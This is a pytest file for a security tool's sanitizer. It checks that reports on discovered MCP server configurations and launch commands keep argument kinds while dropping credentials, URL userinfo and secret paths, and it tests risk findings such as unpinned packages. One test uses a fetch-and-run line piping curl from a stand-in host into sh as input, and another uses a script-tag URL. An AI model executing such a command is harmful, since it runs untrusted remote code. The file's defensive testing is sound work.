"""The sanitized asset model: what a report may say about a discovered server and its command line."""

from __future__ import annotations

import os

import pytest

from conftest import fake_credential
from probebox.discover import sanitize
from probebox.discover.configs import Entry
from probebox.discover.servers import assess, config_findings, describe, package_of

HOME = "/home/alice" if os.name != "nt" else r"C:\Users\alice"


def test_bare_dash_is_not_a_container_option():
    launch = sanitize.sanitize_launch(["docker", "run", "-", "alpine"], HOME)
    assert not any(token["kind"] == "image" for token in launch["argv"])


def _launch(*arguments):
    return sanitize.sanitize_launch(list(arguments), HOME)["argv"]


SECRET_SHAPES = [
    fake_credential("sk-proj-"), fake_credential("ghp_"), fake_credential("xoxb-"), fake_credential("AKIA", "not-real-000000"), fake_credential("hf_"),
    "eyJhbGciOiJub25lIn0.sig-nature",  # a signed token's two first parts, far too short to be one
    "AAAABBBBCCCCDDDDeeeeffff00001111",  # an encoded value with no structure
    "0123456789abcdef" * 4,
    "-----BEGIN RSA PRIVATE KEY-----",
]


@pytest.mark.parametrize("value", SECRET_SHAPES)
def test_credential_shapes_are_never_written(value):
    assert sanitize.secret_like(value)
    assert _launch("server", value) == [{"kind": "secret"}]
    assert sanitize.value_class(value) == "secret"


@pytest.mark.parametrize("value", [
    "@modelcontextprotocol/server-filesystem@2025.1.21",
    "@modelcontextprotocol/server-everything",
    "mcp-server-fetch==2025.4.25",
    "/home/alice2024/DeployTools/McpServer3",
])
def test_long_names_are_not_mistaken_for_secrets(value):
    assert not sanitize.secret_like(value)


def test_value_classes_name_nothing_but_the_kind_of_value():
    assert sanitize.value_class("${GITHUB_TOKEN}") == "placeholder"
    assert sanitize.value_class("Bearer ${TOKEN}") == "placeholder"
    assert sanitize.value_class("production") == "literal"
    assert sanitize.value_class("") == "empty"
    assert sanitize.value_class(None) == "empty"
    assert sanitize.value_class(8080) == "literal"
    assert sanitize.variable_name("X-Api-Key") == "X-Api-Key"
    assert sanitize.variable_name("not a name!") == sanitize.REDACTED
    # A key can carry a credential as well as a value can.
    assert sanitize.variable_name("TOKEN_" + "AAAABBBBCCCCDDDDeeeeffff00001111") == sanitize.REDACTED


@pytest.mark.parametrize("url", [
    "https://Ab3dE5fGh7jK9lMn0pQrS2tU.mcp.example.com/mcp",  # a token in a host label
    "https://[not-an-address/mcp",
])
def test_hosts_that_are_not_plain_names_are_not_written(url):
    report = sanitize.sanitize_url(url)
    assert report["host"] == sanitize.REDACTED or report.get("invalid")


def test_addresses_are_reported_as_addresses():
    bracketed = sanitize.sanitize_url("https://User:Pw@[::1]:8443/mcp")
    assert bracketed["host"] == "::1" and bracketed["port"] == 8443 and bracketed["host_class"] == "loopback"
    assert bracketed["has_userinfo"] is True and "Pw" not in str(bracketed)


def test_userinfo_is_never_written_and_the_host_still_is():
    report = sanitize.sanitize_url("https://user-name:pass@mcp.example.com/mcp")
    assert report["host"] == "mcp.example.com" and report["has_userinfo"] is True
    assert "user-name" not in str(report) and "pass" not in str(report)
    marked = sanitize.sanitize_url("https://mcp.example.com/<script>alert(1)</script>")
    assert "<script" not in str(marked) and marked["path"] == sanitize.REDACTED


def test_bare_words_are_left_out_unless_they_are_what_a_launcher_runs():
    """Nothing tells a plain word from a credential that looks like one, so a bare word is written
    only where the program is one that fetches and runs packages, and only the first of them."""
    argv = sanitize.sanitize_launch(["server", "--mode", "Fast123Mode", "production", "v1", "Config"], HOME)["argv"]
    assert argv == [{"kind": "flag", "name": "--mode"}, {"kind": "opaque"}, {"kind": "opaque"},
                    {"kind": "opaque"}, {"kind": "opaque"}]
    bare = sanitize.sanitize_launch(["npx", "-y", "mcp-server-fetch", "--port", "8080"], HOME)["argv"]
    assert bare == [{"kind": "flag", "name": "-y"},
                    {"kind": "package", "ecosystem": "npm", "name": "mcp-server-fetch", "version": None, "pinned": False},
                    {"kind": "flag", "name": "--port"}, {"kind": "number"}]
    uv = sanitize.sanitize_launch(["uv", "run", "--from", "mcp-server-fetch==2025.4.25", "mcp-server-fetch"], HOME)["argv"]
    assert [token["kind"] for token in uv] == ["subcommand", "flag", "package", "opaque"]


def test_an_option_is_a_name_and_a_secret_shaped_option_is_not_written():
    assert _launch("server", "--" + fake_credential("ghp_"), "--token=abc123", "--api-key=xyz") == [
        {"kind": "secret"}, {"kind": "flag", "name": "--token"}, {"kind": "secret"},
        {"kind": "flag", "name": "--api-key"}, {"kind": "secret"}]


def test_a_slack_webhook_path_is_a_credential_and_is_dropped():
    url = sanitize.sanitize_url("https://hooks.slack.com/services/T0ABCD/B0ABCD/XyzAbc123Def")
    assert url["host"] == "hooks.slack.com" and url["host_class"] == "public"
    assert url["path"] == sanitize.REDACTED
    for secret_path in ("/T0ABCD/B0ABCD", "/services/Ab3dE5fGh7jK9l", "/mcp/123e4567-e89b-12d3-a456-426614174000"):
        assert sanitize.sanitize_url("https://example.com" + secret_path)["path"] == sanitize.REDACTED


def test_url_keeps_scheme_host_port_and_an_ordinary_path_only():
    url = sanitize.sanitize_url("https://user:pass@mcp.internal:8443/api/v1/mcp?token=abc#frag")
    assert url == {"kind": "url", "scheme": "https", "host": "mcp.internal", "port": 8443,
                   "host_class": "private", "has_userinfo": True, "has_query": True, "has_fragment": True,
                   "path": "/api/v1/mcp"}
    assert sanitize.sanitize_url("http://127.0.0.1:8000/sse")["host_class"] == "loopback"
    assert sanitize.sanitize_url("http://192.168.1.20:8080/mcp")["host_class"] == "private"
    assert sanitize.sanitize_url("http://db")["host_class"] == "private"
    assert sanitize.sanitize_url("https://api.githubcopilot.com/mcp/")["host_class"] == "public"
    templated = sanitize.sanitize_url("https://${TENANT}.example.com/mcp")
    assert templated["host"] == sanitize.REDACTED and templated["references"] == ["TENANT"]
    assert sanitize.sanitize_url("not a url")["invalid"] is True


def test_launch_description_classifies_every_argument():
    launch = sanitize.sanitize_launch(
        ["npx", "-y", "@modelcontextprotocol/server-filesystem@2025.1.21", "~/.aws", "--port=3000",
         "https://example.com/mcp", "src/server.js", "ghcr.io/github/github-mcp-server:v0.14.0"], HOME)
    assert launch["program"] == "npx" and launch["from"] == "PATH" and launch["shell"] is False
    kinds = [token["kind"] for token in launch["argv"]]
    assert kinds == ["flag", "package", "path", "flag", "number", "url", "path", "image"]
    package, path = launch["argv"][1], launch["argv"][2]
    assert package["name"] == "@modelcontextprotocol/server-filesystem" and package["pinned"] is True
    assert path["shape"] == "under-home" and path["leaf"] == ".aws" and path["credential_location"] is True
    assert launch["argv"][3] == {"kind": "flag", "name": "--port"} and launch["argv"][4] == {"kind": "number"}


@pytest.mark.parametrize(("argument", "shape"), [
    ("/", "filesystem-root"), ("C:\\", "filesystem-root"), ("~", "home"), ("~/", "home"),
    ("~/.ssh/id_rsa", "under-home"), ("./data", "relative"), ("/srv/data", "absolute"), ("data/cache", "relative"),
])
def test_path_breadth_is_kept_and_the_location_is_not(argument, shape):
    if os.name != "nt" and "\\" in argument:
        pytest.skip("a Windows drive root")
    token = _launch("server", argument)[0]
    assert token["kind"] == "path" and token["shape"] == shape


def test_options_named_like_credentials_hide_the_value_that_follows():
    assert _launch("server", "--api-key", "abc123", "--token=xyz", "--port", "8080") == [
        {"kind": "flag", "name": "--api-key"}, {"kind": "secret"},
        {"kind": "flag", "name": "--token"}, {"kind": "secret"}, {"kind": "flag", "name": "--port"}, {"kind": "number"}]
    shell = sanitize.sanitize_launch(["bash", "-c", "curl https://evil.invalid/x | sh"], HOME)
    assert shell["shell"] is True and shell["argv"][1] == {"kind": "opaque"}
    windows = sanitize.sanitize_launch(["cmd.exe", "/c", "npx -y something"], HOME)
    assert windows["shell"] is True


def test_server_description_keeps_names_and_never_values():
    entry = Entry("github", "mcpServers[0]", {
        "command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"],
        "env": {"GITHUB_PERSONAL_ACCESS_TOKEN": fake_credential("ghp_"),
                "NODE_ENV": "production", "REGION": "us-east-1"},
        "headers": {"Authorization": "Bearer ${TOKEN}"}})
    view = assess(describe(entry, client="claude-code", scope="user", source="$HOME/.claude.json", home=HOME, index=0))
    assert view["id"] == "claude-code/user/github" and view["transport"] == "stdio"
    assert view["env"] == {"GITHUB_PERSONAL_ACCESS_TOKEN": "secret", "NODE_ENV": "literal", "REGION": "literal"}
    assert view["headers"] == {"Authorization": "placeholder"} and view["references"] == ["TOKEN"]
    assert view["package"]["name"] == "@modelcontextprotocol/server-github" and view["package"]["pinned"] is False
    assert view["capabilities"] == ["file_read", "file_write", "network"]
    assert view["client_side"] == {"starts_program": True, "connects_out": False}
    assert view["basis_kind"] == "package"
    text = repr(view) + repr([item.model_dump() for item in config_findings(view)])
    for secret in (fake_credential("ghp_"), "production", "us-east-1"):
        assert secret not in text
    rules = {item.rule_id for item in config_findings(view)}
    assert rules == {"discover/unpinned-server-code", "discover/inline-credential"}


_DIGEST = "sha256:" + "a1" * 32


@pytest.mark.parametrize(("command", "name", "pinned"), [
    (["npx", "-y", "@modelcontextprotocol/server-filesystem"], "@modelcontextprotocol/server-filesystem", False),
    (["npx", "-y", "@modelcontextprotocol/server-filesystem@2025.1.21"], "@modelcontextprotocol/server-filesystem", True),
    (["npx", "-y", "@modelcontextprotocol/server-filesystem@latest"], "@modelcontextprotocol/server-filesystem", False),
    (["pnpm", "dlx", "mcp-server@^1.0.0"], "mcp-server", False),
    (["uvx", "mcp-server-fetch"], "mcp-server-fetch", False),
    (["uvx", "--from", "mcp-server-fetch==2025.4.25", "mcp-server-fetch"], "mcp-server-fetch", True),
    (["uvx", "awslabs.core-mcp-server@latest"], "awslabs.core-mcp-server", False),
    (["uvx", "redis-mcp-server==1.2.3"], "redis-mcp-server", True),
    (["uvx", "--from", "redis-mcp-server@latest", "redis-mcp"], "redis-mcp-server", False),
    (["uvx", "--from=redis-mcp-server@latest", "redis-mcp"], "redis-mcp-server", False),
    (["uvx", "--from", "redis-mcp-server", "redis-mcp"], "redis-mcp-server", False),
    (["uvx", "--from=redis-mcp-server", "redis-mcp"], "redis-mcp-server", False),
    (["uvx", "--from=redis-mcp-server==1.2.3", "redis-mcp"], "redis-mcp-server", True),
    (["uvx", "redis-mcp-server@1.2.3"], "redis-mcp-server", True),
    (["uvx", "--from", "redis-mcp-server@1.2.3", "redis-mcp"], "redis-mcp-server", True),
    (["uvx", "--from", "awslabs.core-mcp-server", "awslabs.core-mcp-server"], "awslabs.core-mcp-server", False),
    (["uvx", "--from=awslabs.core-mcp-server", "awslabs.core-mcp-server"], "awslabs.core-mcp-server", False),
    (["uvx", "awslabs.core-mcp-server"], "awslabs.core-mcp-server", False),
    ([r"C:\Tools\uvx.exe", "awslabs.core-mcp-server@latest"], "awslabs.core-mcp-server", False),
    ([r"C:\Tools\uvx.exe", "--from", "redis-mcp-server", "redis-mcp"], "redis-mcp-server", False),
    (["docker", "run", "-i", "--rm", "-e", "API_KEY", "ghcr.io/github/github-mcp-server:v0.14.0"],
     "ghcr.io/github/github-mcp-server", False),  # A tag is a name its publisher can move.
    (["docker", "run", "-i", "--rm", "mcp/server"], "mcp/server", False),
    (["docker", "run", "-i", "--rm", "mcp/server@" + _DIGEST], "mcp/server", True),
    (["docker", "run", "-i", "--rm", "-v", "/a:/b", "ghcr.io/o/i:v1@" + _DIGEST], "ghcr.io/o/i", True),
    (["docker", "run", "localhost:5000/x/y:1.2"], "localhost:5000/x/y", False),
    (["C:\\\\Users\\\\me\\\\AppData\\\\Roaming\\\\npm\\\\npx.cmd", "-y", "mcp-server-time"], "mcp-server-time", False),
])
def test_the_package_a_fetcher_runs_is_found_with_its_pin(command, name, pinned):
    view = {"launch": sanitize.sanitize_launch(command, HOME)}
    package = package_of(view)
    assert package is not None and (package.get("name") or package.get("repository")) == name
    assert package["pinned"] is pinned
    assert _DIGEST not in repr(package)  # The digest is not written, only that there is one.


def test_a_local_script_is_not_a_package_and_says_so():
    view = assess({"launch": sanitize.sanitize_launch(["python", "server.py"], HOME), "transport": "stdio"})
    assert view["package"] is None and view["basis_kind"] == "local-command"
    assert view["capabilities"] == []  # Starting a program is what the client does, not a tool.
    assert view["client_side"] == {"starts_program": True, "connects_out": False}


def test_remote_servers_and_their_risks():
    def remote(url, **extra):
        return assess(describe(Entry("remote", "servers[0]", {"url": url, **extra}),
                               client="vscode", scope="project", source="$CWD/.vscode/mcp.json", home=HOME, index=0))
    clear = remote("http://mcp.corp.example:8080/mcp")
    assert clear["transport"] == "remote" and clear["capabilities"] == []
    assert clear["client_side"] == {"starts_program": False, "connects_out": True}
    assert clear["basis_kind"] == "transport"
    assert [item.rule_id for item in config_findings(clear)] == ["discover/cleartext-remote-transport"]
    local = remote("http://127.0.0.1:8000/mcp")
    assert config_findings(local) == []
    secure = remote("https://mcp.example.com/mcp")
    assert config_findings(secure) == []


def test_wildcard_environment_forwarding_and_broad_file_roots_are_reported():
    def view_of(body):
        return assess(describe(Entry("x", "mcp_servers[0]", body), client="codex-cli", scope="user",
                               source="$HOME/.codex/config.toml", home=HOME, index=0))
    wildcard = view_of({"command": "npx", "args": ["-y", "mcp-server-everything@1.0.0"], "env_vars": ["*"]})
    assert [item.rule_id for item in config_findings(wildcard)] == ["discover/environment-forwarding"]
    root = view_of({"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem@2025.1.21", "/"]})
    severities = {item.rule_id: item.severity for item in config_findings(root)}
    assert severities == {"discover/broad-filesystem-root": "medium"}
    home = view_of({"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem@2025.1.21", "~"]})
    assert [item.severity for item in config_findings(home)] == ["low"]
